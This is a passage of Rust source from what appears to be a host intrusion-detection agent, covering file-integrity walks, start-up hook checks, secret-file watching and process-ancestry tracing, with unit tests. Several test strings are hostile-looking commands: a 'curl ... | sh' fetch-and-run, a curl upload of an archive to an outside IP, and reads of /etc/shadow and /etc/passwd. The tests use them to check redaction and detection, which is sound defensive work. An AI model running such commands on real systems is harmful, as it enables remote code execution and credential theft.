        out.extend(memory.daily.summaries());
        if memory.take_changed() {
            state.touch();
        }
        out.into_iter().map(tidy).collect()
    }

    /// Files that run something by themselves, on top of what the integrity
    /// monitor looks at.
    pub fn start_up_files(&mut self, cfg: &Config, state: &mut State) -> Vec<Finding> {
        if !self.on || !startup_rules(cfg).hooks {
            return Vec::new();
        }
        let (root, memory) = (Path::new("/"), &mut state.extended);
        let places = places::Places::now();
        let mut out = self.startup.system(root, &places, &mut memory.startup);
        out.extend(self.startup.package_scripts(root));
        memory.changed |= std::mem::take(&mut self.startup.changed);
        out.into_iter()
            .map(|f| without_lines(cfg, tidy(f)))
            .collect()
    }

    /// The next pass looks at all files, whenever the last one did.
    pub fn look_at_everything(&mut self) {
        self.walked_at = None;
        self.startup.look_at_everything();
        self.firewall.look_soon();
    }

    /// Is it time to look at all files again?
    pub fn due(&self, cfg: &Config) -> bool {
        let every = Duration::from_secs(cfg.detect.fim_interval_secs);
        self.on
            && (startup::waited_long_enough()
                || self.walked_at.is_some_and(|t| t.elapsed() >= every))
    }

    /// Look closer at what the integrity monitor found.
    pub fn sort_out(&mut self, state: &mut State, found: &mut Vec<Finding>) {
        if self.on {
            let mut held = Vec::new();
            hooks::sort_out(found, &mut held);
            state.extended.hold(held);
        }
    }

    /// Files, about every `fim_interval_secs`.
    pub fn slow(
        &mut self,
        cfg: &Config,
        state: &mut State,
        fim: &Fim,
        all: &[ProcInfo],
    ) -> Vec<Finding> {
        let mut out = Vec::new();
        // (Also where all of these rules are off now: that may be the change.)
        self.config.start(cfg, state);
        if !self.on {
            return out;
        }
        let active = |r: &str| rule_active(cfg, r);
        // A change to a watched file brings this pass forward. That is no
        // reason to look at all the others. (A little early is fine: this is
        // called just after the time that counts for the pass.)
        let early = Duration::from_secs(cfg.agent.interval_secs);
        let every = Duration::from_secs(cfg.detect.fim_interval_secs);
        let due = self.walked_at.is_none_or(|t| t.elapsed() + early >= every);
        if due {
            self.walked_at = Some(Instant::now());
            self.walk(cfg, state, fim, all, &mut out);
        }
        let memory = &mut state.extended;
        if active(firewall::RULE) {
            out.extend(self.firewall.look(memory));
        }
        memory.firewall_waits = active(firewall::RULE) && self.firewall.waits();
        memory.web_waits = active(web::RULE) && self.web.waits();
        if active(traces::DNS_RULE) {
            out.extend(traces::name_servers(memory, &places::Places::now(), all));
        }
        if active(traces::CONFIG_RULE) {
            out.extend(self.config.scan(memory));
        }
        out.into_iter()
            .map(|f| without_lines(cfg, tidy(f)))
            .collect()
    }

    /// Look at many files.
    fn walk(
        &mut self,
        cfg: &Config,
        state: &mut State,
        fim: &Fim,
        all: &[ProcInfo],
        out: &mut Vec<Finding>,
    ) {
        let active = |r: &str| rule_active(cfg, r);
        self.homes = homes();
        // Where it is safe to look: nothing below may wait for a file server.
        let places = places::Places::now();
        let on = (
            active(programs::PROGRAM_RULE),
            active(programs::SETUID_RULE),
        );
        if on.0 || on.1 {
            if !std::mem::replace(&mut self.programs_read, true) {
                let kept = state.is_kept_in(&cfg.agent.state_dir);
                self.programs =
                    programs::Programs::new(Path::new("/"), kept.then_some(&*cfg.agent.state_dir));
            }
            let watched: BTreeSet<&str> = if active(super::fim::PROGRAM_RULE) {
                fim.programs().collect()
            } else {
                BTreeSet::new()
            };
            // (Also once it is a link: that rule looks at what it leads to.)
            let is = |w: &Path, p: &Path| {
                w.file_name() == p.file_name()
                    && w.parent()
                        .map(std::fs::canonicalize)
                        .is_some_and(|d| d.is_ok_and(|d| Some(&*d) == p.parent()))
            };
            let covered = |p: &str| {
                let name = crate::util::basename(p);
                ["/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/"]
                    .iter()
                    .any(|d| {
                        p.starts_with("/usr/") && watched.contains(&*format!("{}{}", d, name))
                            || watched.contains(p)
                    })
                    && fim.programs().any(|w| is(Path::new(w), Path::new(p)))
            };
            let found = self.programs.scan(&programs::Look {
                homes: &self.homes,
                covered: &covered,
                places: &places,
                programs: on.0,
                setuid: on.1,
            });
            state.extended.hold(found);
        }
        let extra = active(decoys::RULE) && cfg.honeytokens.enabled;
        if active(web::RULE) || active(starts::SERVICE_RULE) || extra {
            web::read_roots(&places);
        }
        if extra {
            self.decoys.plant(cfg, state, &places);
        }
        if active(secrets::RULE) {
            let decoys: BTreeSet<&str> = state
                .honeytokens
                .keys()
                .chain(state.extra_decoys.keys())
                .map(String::as_str)
                .chain(state.decoys.iter().map(|d| d.path.as_str()))
                .collect();
            self.secret_files = self
                .secrets
                .look(&self.homes, &places, &|p| decoys.contains(p));
            files::mark_secrets(&self.secret_files);
        }
        #[cfg(target_os = "linux")]
        if active(recovery::RULE) || active(guests::RULE) {
            let node = &mut state.extended.removals.node;
            self.guests.look(&places, tripvex_common::now(), node);
        }
        if active(web::RULE) || active(encryption::RULE) || active(programs::SETUID_RULE) {
            let _ = files::mark_file_systems();
        }
        if active(web::RULE) {
            let users = web_users(all, cfg);
            self.web
                .look(&places, files::covers, &users, &mut state.extended);
        }
        if active(traces::LOG_RULE) {
            // `log.truncated` reads the login logs where no journal is read.
            let journal = ["/var/log/journal", "/run/log/journal"];
            let look = traces::Look {
                root: Path::new("/var/log"),
                places: &places,
                busy: (Packages::here_with_apk().busy)(),
                logins: active("log.truncated")
                    && (super::logins::syslog_daemon(all)
                        || !journal.iter().any(|d| Path::new(d).is_dir())),
                now: tripvex_common::now(),
            };
            out.extend(self.logs.scan(&look, &mut state.extended.logs));
        }
        if active(traces::HISTORY_RULE) {
            out.extend(self.histories.scan(&self.homes, &places));
        }
    }

    /// Directories the kernel should report changes in, with those of the
    /// integrity monitor.
    pub fn watch_dirs(&self, cfg: &Config, others: Dirs) -> Dirs {
        if !self.on {
            return others;
        }
        let mut out = others;
        if startup_rules(cfg).hooks {
            out.extend(startup::Startup::watch_dirs(Path::new("/")));
        }
        let mut add = |p: &Path| {
            if let (Some(d), Some(n)) = (p.parent(), p.file_name()) {
                out.push((
                    d.to_path_buf(),
                    Some(vec![n.to_string_lossy().into_owned()]),
                ));
            }
        };
        if self.on && rule_active(cfg, traces::CONFIG_RULE) {
            add(self.config.path());
        }
        if self.on && rule_active(cfg, traces::DNS_RULE) {
            add(Path::new(traces::RESOLV));
            add(Path::new(traces::NSSWITCH));
        }
        merged(out)
    }

    /// The same with those in the homes of users, where a change is no reason
    /// to look at everything else.
    pub fn watch_homes(&self, cfg: &Config, others: &Dirs) -> Dirs {
        let on = startup_rules(cfg);
        if !self.on || !on.any() {
            return others.clone();
        }
        startup::Startup::watch_homes(on, &user_homes(), others)
    }

    /// The agent was started with other settings than before. The new ones
    /// must not decide whether that is reported.
    pub fn started_differently(&mut self) -> Option<Finding> {
        let mut f = self.config.at_start()?;
        super::playbook::annotate(&mut f);
        Some(f)
    }

    /// Is this reported whatever `alert.min_severity` is now?
    pub fn is_sure(&self, f: &Finding) -> bool {
        self.config.is_sure(f)
    }

    /// Findings that waited for a package manager and need not any longer.
    pub fn judged(&mut self, state: &mut State) -> Vec<Finding> {
        if !self.on {
            return Vec::new();
        }
        let memory = &mut state.extended;
        let places = self.places_for(memory);
        let around = ask::Around {
            homes: &self.homes,
            places: &places,
        };
        let out = if std::mem::take(&mut self.first) {
            memory.changed |= !memory.held.is_empty();
            self.asker.at_once(&mut memory.held, &around)
        } else {
            let (out, changed) = self.asker.judged(&mut memory.held, &around);
            memory.changed |= changed;
            out
        };
        memory.changed |= !memory.learned;
        memory.learned = true;
        if memory.take_changed() {
            state.touch();
        }
        out.into_iter().map(tidy).collect()
    }

    /// Where files are looked up. (Not asked for in vain: most of the time
    /// nothing waits.)
    fn places_for(&self, memory: &Memory) -> places::Places {
        if memory.held.is_empty() {
            Default::default()
        } else {
            places::Places::now()
        }
    }

    /// The state has been saved, with the findings that wait. Now the changes
    /// they are about need not be found again.
    pub fn saved(&mut self, state: &State) {
        if self.on && !state.unsaved() {
            self.programs.save();
        }
    }

    /// Still waiting, as they are.
    pub fn unchecked(&self, state: &State) -> Vec<Finding> {
        let memory = &state.extended;
        let around = ask::Around {
            homes: &self.homes,
            places: &self.places_for(memory),
        };
        let held = memory.held.iter().filter(|h| !h.told);
        let found = ask::unchecked(held, &around);
        found.into_iter().map(tidy).collect()
    }

    /// The agent stops, and reports them unchecked.
    pub fn told(state: &mut State) {
        if !state.extended.held.is_empty() {
            state.extended.held.iter_mut().for_each(|h| h.told = true);
            state.touch();
        }
    }

    pub fn stop_waiting(state: &mut State) {
        if !state.extended.held.is_empty() {
            state.extended.held.clear();
            state.touch();
        }
    }
}

/// Say so where a finding is about something the attack tool ARTEX leaves
/// behind: `proc.campaign_name` for what the other rules find.
pub fn mark_campaign(cfg: &Config, f: &mut Finding) {
    if rule_active(cfg, campaign::RULE) {
        let set = cfg.rules.get(campaign::RULE).and_then(|r| r.severity);
        let by_root = |p: &str| campaign::by_root(&places::Places::now(), p);
        campaign::mark(f, set.unwrap_or(tripvex_common::Severity::High), &by_root);
    }
}

/// Snapshots, backups and guests that were removed. Both rules look at the same
/// things: what one of them finds makes the other's worse.
fn removed<'a>(
    recovery: &mut recovery::Recovery,
    guests: &mut guests::Guests,
    new: impl Iterator<Item = &'a Captured>,
    all: &[ProcInfo],
    now: u64,
    memory: &mut Memory,
    on: impl Fn(&str) -> bool,
) -> Vec<Finding> {
    for c in new {
        recovery.started(c, now);
        guests.started(c, now);
    }
    guests.pass(all, now, &mut memory.removals.node);
    let disks = match guests.is_node() {
        true => recovery.guests_disks(now, &guests.explains(now)),
        false => Vec::new(),
    };
    let mut found = recovery.judged(now, guests.is_node());
    found.extend(guests.judged(disks, now, &mut memory.removals.node));
    memory.removals_wait = recovery.waits() || guests.waits();
    // (Before they are noted: what is switched off makes nothing worse.)
    found.retain(|f| on(&f.f.rule));
    recovery.tell(found, memory, now)
}

/// The rules about start-up files that are on.
fn startup_rules(cfg: &Config) -> startup::On {
    let on = |r: &str| !cfg.watch.disable_defaults && rule_active(cfg, r);
    startup::On {
        hooks: on(hooks::RULE),
        shell: on(hooks::PROFILE_RULE),
    }
}

/// The memory of an agent that is no longer new.
#[cfg(test)]
fn old_memory() -> Memory {
    Memory {
        learned: true,
        told_since: 1,
        ..Default::default()
    }
}

#[cfg(test)]
pub fn waiting(f: Finding) -> Memory {
    Memory {
        held: vec![Held::new(f, "/usr/bin/x".into(), ask::Kind::Program)],
        ..Default::default()
    }
}

fn note_logins(logins: &mut VecDeque<(Instant, ProcInfo)>, started: &[Captured], now: Instant) {
    let old = |t: &Instant| now.saturating_duration_since(*t) > Duration::from_secs(60);
    logins.retain(|(t, _)| !old(t));
    for c in started {
        // (`su` can become a shell.)
        logins.retain(|(_, p)| p.pid != c.p.pid);
        if secrets::looks_up_accounts(&c.p) {
            if logins.len() >= 256 {
                logins.pop_front();
            }
            logins.push_back((now, c.p.clone()));
        }
    }
}

/// What a process was that is gone and that nobody saw. For every job, crond
/// starts one that looks up the account, or that runs `unix_chkpwd` to do so
/// (with SELinux), and with a short job that is over in no time.
///
/// `started_by`: who started a process, and how many programs it ran since.
/// `ran`: the program for looking up accounts that this one opened.
fn what_it_was<'a, I: Iterator<Item = &'a ProcInfo>>(
    pid: u32,
    started_by: impl Fn(u32) -> Option<(u32, u32)>,
    ran: Option<String>,
    known: impl Fn() -> I,
) -> Option<ProcInfo> {
    let (mut at, programs) = started_by(pid)?;
    // Up to the first that is known, past those that were the same program.
    let mut up = 0;
    let parent = loop {
        if let Some(p) = known().filter(|p| p.pid == at).last() {
            break p;
        }
        up += 1;
        at = started_by(at).filter(|(_, n)| *n == 0 && up < 4)?.0;
    };
    match (programs, ran) {
        // It ran no program of its own: so it was the same as its parent.
        (0, _) => Some(ProcInfo {
            pid,
            ppid: at,
            start: 0,
            ..parent.clone()
        }),
        // Anybody can open that file. What a shell started can be anything.
        (1, Some(exe)) if secrets::may_check(parent) => Some(ProcInfo {
            pid,
            ppid: at,
            name: crate::util::basename(&exe).to_string(),
            exe,
            ..Default::default()
        }),
        _ => None,
    }
}

/// Of a process that ended while it was looked at only the program is known:
/// not what it ran, nor who started it.
fn was_read(p: &ProcInfo) -> bool {
    p.start > 0 || !p.cmdline.is_empty()
}

/// What stands above a process, past those that are gone: of `php`, `sh -c`
/// and `cat` only the first may still be there. `started_by`: who started it.
fn ancestors(
    p: &ProcInfo,
    all: &[ProcInfo],
    started: &[Captured],
    started_by: impl Fn(u32) -> Option<u32>,
) -> Vec<ProcInfo> {
    let up = |pid: u32| all.iter().find(|q| q.pid == pid);
    let mut at = p.ppid;
    for _ in 0..4 {
        if let Some(q) = up(at) {
            let more = |q: &&ProcInfo| up(q.ppid).filter(|n| n.pid != q.pid);
            let above = std::iter::successors(Some(q), more);
            return above.take(3).cloned().collect();
        }
        let gone = started.iter().rfind(|c| c.p.pid == at);
        if let Some(c) = gone.filter(|c| c.ancestors.first().is_some_and(was_read)) {
            let above = std::iter::once(&c.p).chain(&c.ancestors);
            return above.cloned().collect();
        }
        match started_by(at) {
            Some(by) => at = by,
            None => break,
        }
    }
    Vec::new()
}

/// The users that web services run as.
#[cfg(unix)]
fn web_users(all: &[ProcInfo], cfg: &Config) -> HashMap<u32, ProcInfo> {
    use std::os::unix::fs::MetadataExt;
    let web = |p: &&ProcInfo| procs::is_service(p, cfg) == Some(true);
    let mut out = HashMap::new();
    for p in all.iter().filter(web) {
        if let Ok(m) = std::fs::metadata(format!("/proc/{}", p.pid)) {
            out.entry(m.uid()).or_insert_with(|| p.clone());
        }
    }
    out
}

#[cfg(not(unix))]
fn web_users(_all: &[ProcInfo], _cfg: &Config) -> HashMap<u32, ProcInfo> {
    HashMap::new()
}

/// Start listening for what these rules need. One line for each source.
#[cfg(target_os = "linux")]
pub fn start(cfg: &Config) -> Vec<String> {
    let active = |r: &str| rule_active(cfg, r);
    let mut out = Vec::new();
    if !RULES.iter().any(|r| active(r)) {
        return out;
    }
    let _ = LISTENING.set(cfg.clone());
    let want = files::Want {
        scripts: active(web::RULE),
        encryption: active(encryption::RULE),
        programs: active(programs::SETUID_RULE),
    };
    if want.scripts || want.encryption || want.programs {
        out.push(files::start_writes(cfg, want));
    }
    if active(secrets::RULE) {
        out.push(files::start_opens());
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_directory_two_parts_ask_for_is_watched_once_with_all_names() {
        let some = |n: &[&str]| Some(n.iter().map(|n| n.to_string()).collect::<Vec<_>>());
        let got = merged(vec![
            ("/etc".into(), some(&["passwd"])),
            ("/etc/cron.d".into(), some(&["x"])),
            ("/etc".into(), some(&["profile", "passwd"])),
            ("/etc/cron.d".into(), None),
        ]);
        assert_eq!(
            got,
            [
                (PathBuf::from("/etc"), some(&["passwd", "profile"])),
                (PathBuf::from("/etc/cron.d"), None),
            ]
        );
    }

    #[test]
    fn none_of_it_runs_by_default() {
        let c = Config::default();
        assert!(!Extended::new(&c).on);
        assert!(!RULES.iter().any(|r| rule_active(&c, r)));
        let f = super::super::fim::Fim::new(&c);
        assert!(!f
            .watch_dirs()
            .iter()
            .any(|(d, _)| d.ends_with("update-motd.d")));
        let one = Config::parse("[rules.\"cred.read\"]\nenabled = true").unwrap();
        assert_eq!(Extended::new(&one).on, cfg!(target_os = "linux"));
        assert!(rule_active(&one, secrets::RULE) && !rule_active(&one, web::RULE));
    }

    #[test]
    fn a_week_to_learn_what_a_host_does() {
        // (Also the state of version 0.8.0.)
        let mut m: Memory = serde_json::from_str(r#"{"learned":true}"#).unwrap();
        assert!(!m.knows_the_host(20_000) && m.take_changed());
        assert!(!m.knows_the_host(20_007) && !m.take_changed());
        assert!(m.knows_the_host(20_008));
        // A small computer starts in 1970, until it has asked for the time.
        assert!(!m.knows_the_host(0) && !m.take_changed());
        assert!(m.knows_the_host(20_009));
        assert!(!m.knows_the_host(19_900), "the clock was ahead");
        assert!(m.knows_the_host(19_908));
        m.start_over();
        assert!(!m.knows_the_host(19_909));
    }

    /// It was installed, and the host switched off for the winter.
    #[test]
    fn days_without_the_agent_teach_nothing() {
        let mut m = Memory::default();
        let days = (20_000..20_003).chain(20_100..20_107);
        let knows = days.map(|day| {
            m.runs_today(day);
            m.knows_the_host(day)
        });
        let knows: Vec<bool> = knows.collect();
        assert_eq!(knows.iter().position(|k| *k), Some(8));
    }

    #[test]
    fn the_same_thing_on_another_day() {
        for (a, b) in [
            ("/opt/app-1.2.3/bin/x", "/opt/app-1.2.14/bin/x"),
            (
                "/srv/releases/20261230101500/run",
                "/srv/releases/20270102083000/run",
            ),
            (
                "/var/www/cache/3f9a0c1d2e4b5a6f.php",
                "/var/www/cache/a01b2c3d4e5f6071.php",
            ),
            (
                "/srv/app/releases/a3f9c1e/bin/app",
                "/srv/app/releases/0c2e9fd/bin/app",
            ),
            (
                "/srv/app/releases/a3f9c1e/bin/app",
                "/srv/app/releases/1234567/bin/app",
            ),
            ("/srv/ci/8f3kQz/run.sh", "/srv/ci/Lm2pXa/run.sh"),
            ("/opt/python3/bin/x", "/opt/python4/bin/x"),
        ] {
            assert_eq!(without_numbers(a), without_numbers(b));
        }
        assert_ne!(without_numbers("/opt/a/x"), without_numbers("/opt/b/x"));
        assert_eq!(without_numbers("/opt/decade/x"), "/opt/decade/x");
        assert_eq!(without_numbers(r"C:\ci\8f3kQz\x"), r"C:\ci\#\x");
        assert_eq!(without_numbers("/opt/python3/x"), "/opt/python#/x");
        // Another place, or another program there.
        for other in [
            "/srv/app/releases/a3f9c1e/bin/tool",
            "/srv/app/a3f9c1e/bin/app",
            "/srv/www/releases/a3f9c1e/bin/app",
        ] {
            let known = without_numbers("/srv/app/releases/b71d0aa/bin/app");
            assert_ne!(without_numbers(other), known);
        }
        // Not the name of the program itself.
        assert_ne!(
            without_numbers("/srv/x/8f3kQz"),
            without_numbers("/srv/x/Lm2pXa")
        );
    }

    #[test]
    fn the_same_program_after_an_update() {
        let node = "/nix/store/0a1b2c3d4f5g6h7i8j9k0l1m2n3p4q5r-nodejs-22.3.0/bin/node";
        for (a, b) in [
            (
                node,
                "/nix/store/zzzb2c3d4f5g6h7i8j9k0l1m2n3p4q5r-nodejs-22.12/bin/node (deleted)",
            ),
            ("/opt/app-1.2/bin/x", "/opt/app-1.2.14/bin/x"),
            ("/usr/bin/python3.11", "/usr/bin/python3.13"),
            (
                "/srv/app/releases/a3f9c1e/run",
                "/srv/app/releases/0c2e9fd/run",
            ),
            (
                "/opt/frp_0.61.0_linux_amd64/frpc",
                "/opt/frp_0.61.1_linux_amd64/frpc",
            ),
        ] {
            assert_eq!(same_program(a), same_program(b));
        }
        assert_eq!(same_program(node), "/nix/store/nodejs-#/bin/node");
        assert_eq!(same_program("/usr/sbin/sshd"), "/usr/sbin/sshd");
        for other in [
            "/nix/store/0a1b2c3d4f5g6h7i8j9k0l1m2n3p4q5r-python-22.3.0/bin/node",
            "/nix/store/short-nodejs-22.3.0/bin/node",
            "/home/ann/nix/store/0a1b2c3d4f5g6h7i8j9k0l1m2n3p4q5r-nodejs-22.3.0/bin/node",
            "/nix/store/0a1b2c3d4f5g6h7i8j9k0l1m2n3p4q5r-nodejs-22.3.0/bin/npm",
        ] {
            assert_ne!(same_program(other), same_program(node), "{}", other);
        }
    }

    #[test]
    fn a_book_does_not_grow_for_ever() {
        let mut b = Book::default();
        assert!(b.learn("a".into()) && !b.learn("a".into()));
        (0..2 * MAX_BOOK).for_each(|i| {
            b.learn(format!("{:05}", i));
        });
        assert_eq!(b.seen.len(), MAX_BOOK);
        // What is seen every day stays.
        let mut b = Book::default();
        for i in 0..2 * MAX_BOOK {
            b.learn(format!("{}", i));
            assert_eq!(b.learn("daily".into()), i == 0);
        }
        assert!(b.knows("daily") && !b.knows("3"));
        let m: Memory = serde_json::from_str("{}").unwrap();
        assert!(!m.learned);
    }

    #[test]
    fn no_passwords_in_findings() {
        for (cmd, want) in [
            (
                "curl -u backup:abc123 -T /tmp/x.tgz http://192.0.2.1/x",
                "curl -u backup:*** -T /tmp/x.tgz http://192.0.2.1/x",
            ),
            (
                "mysqldump -pabc123 -h db shop",
                "mysqldump -p*** -h db shop",
            ),
            ("mysqldump -p shop", "mysqldump -p shop"),
            (
                "mount -t cifs --password=abc",
                "mount -t cifs --password=***",
            ),
            ("x --password abc --host h", "x --password *** --host h"),
            (
                "rsync ftp://ann:abc@example.com/x",
                "rsync ftp://ann:***@example.com/x",
            ),
            (
                "curl -H Authorization: Bearer abc http://example.com",
                "curl -H Authorization: Bearer *** http://example.com",
            ),
            (
                "openssl enc -pass pass:abc -in x",
                "openssl enc -pass pass:*** -in x",
            ),
            ("sh -c TOKEN=abc ./run", "sh -c TOKEN=*** ./run"),
            (
                "curl -H X-aws-ec2-metadata-token: abc== http://192.0.2.1/",
                "curl -H X-aws-ec2-metadata-token: *** http://192.0.2.1/",
            ),
            (
                "curl -H X-aws-ec2-metadata-token:abc http://192.0.2.1/",
                "curl -H X-aws-ec2-metadata-token:*** http://192.0.2.1/",
            ),
            ("ssh -p 22 ann@example.com", "ssh -p 22 ann@example.com"),
            ("tar cf /x.tar /etc/passwd", "tar cf /x.tar /etc/passwd"),
        ] {
            assert_eq!(shown(cmd), want);
        }
        let f = Finding::new(hooks::RULE, tripvex_common::Severity::Low, "x")
            .ev("commands", "export PATH=/x\nexport API_TOKEN=abc")
            .ev("sender_cmdline", "mysqldump -psecret db");
        let f = tidy(f).evidence;
        assert_eq!(f["commands"], "export PATH=/x\nexport API_TOKEN=***");
        assert_eq!(f["sender_cmdline"], "mysqldump -p*** db");
    }

    #[test]
    fn lines_of_files_go_out_without_secrets_or_not_at_all() {
        let l = [
            "export API_TOKEN=abcdef123",
            "curl\thttp://example.com/x | sh",
        ];
        let mut f = Finding::new(hooks::RULE, tripvex_common::Severity::Low, "x");
        f.changed_lines = new_lines(&l.map(String::from), mask::Style::Shell);
        assert_eq!(
            f.changed_lines,
            "+ export API_TOKEN=[hidden]\n+ curl http://example.com/x | sh"
        );
        let mut cfg = Config::default();
        assert!(!without_lines(&cfg, f.clone()).changed_lines.is_empty());
        cfg.watch.show_changes = ShowChanges::Off;
        let f = without_lines(&cfg, f);
        assert_eq!(f.changed_lines, "");
        assert!(f.evidence["not_shown"].contains("show_changes"));

        let many: Vec<String> = (0..25).map(|n| format!("alias a{}=ls", n)).collect();
        let l = new_lines(&many, mask::Style::Shell);
        assert_eq!(l.lines().count(), 21);
        assert!(l.ends_with("+ alias a19=ls\n(5 more changed lines are not shown)"));
        let long: Vec<String> = (0..20).map(|_| "x y ".repeat(60)).collect();
        let l = new_lines(&long, mask::Style::Shell);
        assert!(l.chars().count() < 3600 && l.ends_with("more changed lines are not shown)"));
    }

    #[test]
    fn logins_of_the_last_minute_are_known() {
        let c = |pid: u32, exe: &str| Captured {
            p: ProcInfo {
                pid,
                exe: exe.into(),
                name: crate::util::basename(exe).into(),
                ..Default::default()
            },
            opened: false,
            ancestors: Vec::new(),
            started_by: Vec::new(),
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        };
        let t = Instant::now();
        let mut l = VecDeque::new();
        note_logins(&mut l, &[c(1, "/usr/bin/sudo"), c(2, "/usr/bin/ls")], t);
        note_logins(&mut l, &[c(3, "/usr/bin/su")], t + Duration::from_secs(30));
        let pids = |l: &VecDeque<(Instant, ProcInfo)>| -> Vec<u32> {
            l.iter().map(|(_, p)| p.pid).collect()
        };
        assert_eq!(pids(&l), [1, 3]);
        // What it became.
        note_logins(
            &mut l,
            &[c(3, "/usr/bin/bash")],
            t + Duration::from_secs(31),
        );
        assert_eq!(pids(&l), [1]);
        note_logins(&mut l, &[], t + Duration::from_secs(61));
        assert!(l.is_empty());
        let many: Vec<Captured> = (1..=300).map(|n| c(n, "/usr/bin/sudo")).collect();
        note_logins(&mut l, &many, t);
        assert_eq!((l.len(), l[0].1.pid), (256, 45));
    }

    /// How crond looks up the account for a job.
    #[test]
    fn a_process_that_was_gone_before_anybody_saw_it() {
        let p = |pid: u32, exe: &str| ProcInfo {
            pid,
            ppid: 1,
            start: 5,
            exe: exe.into(),
            name: crate::util::basename(exe).into(),
            ..Default::default()
        };
        let all = [
            p(1, "/usr/lib/systemd/systemd"),
            p(40, "/usr/sbin/crond"),
            p(41, "/usr/bin/bash"),
        ];
        let by = |pid: u32| match pid {
            50 => Some((40, 0)),
            51 => Some((50, 0)),
            52 => Some((50, 1)),
            53 => Some((50, 2)),
            54 => Some((41, 1)),
            55 => Some((52, 1)),
            60 => Some((61, 0)),
            61 => Some((60, 0)),
            _ => None,
        };
        let was = |pid: u32, ran: Option<&str>| {
            what_it_was(pid, by, ran.map(String::from), || all.iter())
        };
        let is = was(50, None).unwrap();
        assert_eq!((is.pid, is.ppid, is.start), (50, 40, 0));
        assert_eq!(is.exe, "/usr/sbin/crond");
        assert_eq!(was(51, None).unwrap().exe, "/usr/sbin/crond");

        let check = Some("/usr/sbin/unix_chkpwd");
        let is = was(52, check).unwrap();
        assert_eq!((is.name.as_str(), is.ppid), ("unix_chkpwd", 40));
        let hashes = secrets::Watched {
            path: "/etc/shadow".into(),
            real: "/etc/shadow".into(),
            id: (1, 1),
            kind: "hashes",
        };
        assert!(secrets::meant_for(&is, &hashes));
        assert!(was(52, None).is_none(), "the job itself, for all we know");
        assert!(was(53, check).is_none(), "`sh` and then something else");
        assert!(was(54, check).is_none(), "a shell started it");
        assert!(was(55, check).is_none(), "something of the job");
        assert!(was(60, check).is_none(), "in a circle");
        assert!(was(70, check).is_none(), "nobody knows it");

        // What `sudo` started looks up the account, or is what it was told to
        // start.
        for (cmdline, check) in [
            ("sudo -u alice true", true),
            ("sudo cat /usr/sbin/unix_chkpwd /etc/shadow", false),
        ] {
            let mut sudo = p(41, "/usr/bin/sudo");
            sudo.cmdline = cmdline.into();
            let ran = Some("/usr/sbin/unix_chkpwd".to_string());
            let is = what_it_was(54, by, ran, || std::iter::once(&sudo));
            assert_eq!(is.is_some(), check, "{}", cmdline);
        }
    }

    #[test]
    fn who_started_it_is_found_past_those_that_are_gone() {
        let p = |pid: u32, ppid: u32, cmdline: &str| ProcInfo {
            pid,
            ppid,
            start: 5,
            cmdline: cmdline.into(),
            ..Default::default()
        };
        let (init, php) = (p(1, 0, "init"), p(7, 1, "php -S"));
        let all = [init.clone(), php.clone()];
        let sh = starts::tests::captured(p(20, 7, "sh -c"), &[php, init]);
        let husk = starts::tests::captured(p(20, 7, "sh -c"), &[ProcInfo::default()]);
        let nobody = |_| None;
        let forks = |pid| match pid {
            22 => Some(21),
            21 => Some(20),
            20 => Some(7),
            _ => None,
        };
        let of = |ppid: u32, started: &[Captured], by: &dyn Fn(u32) -> Option<u32>| {
            let above = ancestors(&p(30, ppid, "cat"), &all, started, by);
            above.iter().map(|a| a.pid).collect::<Vec<_>>()
        };
        assert_eq!(of(7, &[], &nobody), [7, 1]);
        assert_eq!(of(20, &[sh], &nobody), [20, 7, 1]);
        assert!(of(20, &[], &nobody).is_empty());
        assert_eq!(of(20, &[husk], &forks), [7, 1]);
        assert_eq!(of(22, &[], &forks), [7, 1]);
        assert!(of(30, &[], &|pid| Some(pid)).is_empty(), "in a circle");
    }

    #[test]
    fn whose_homes_count() {
        let passwd = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nann:x:1000:1000::/home/ann:/bin/zsh\npostgres:x:105:1::/var/lib/postgresql:/bin/bash\nsync:x:4:65534::/bin:/bin/sync\n";
        let want = ["/root", "/home/ann", "/var/lib/postgresql"].map(PathBuf::from);
        assert_eq!(homes_in(passwd), want);
    }
}
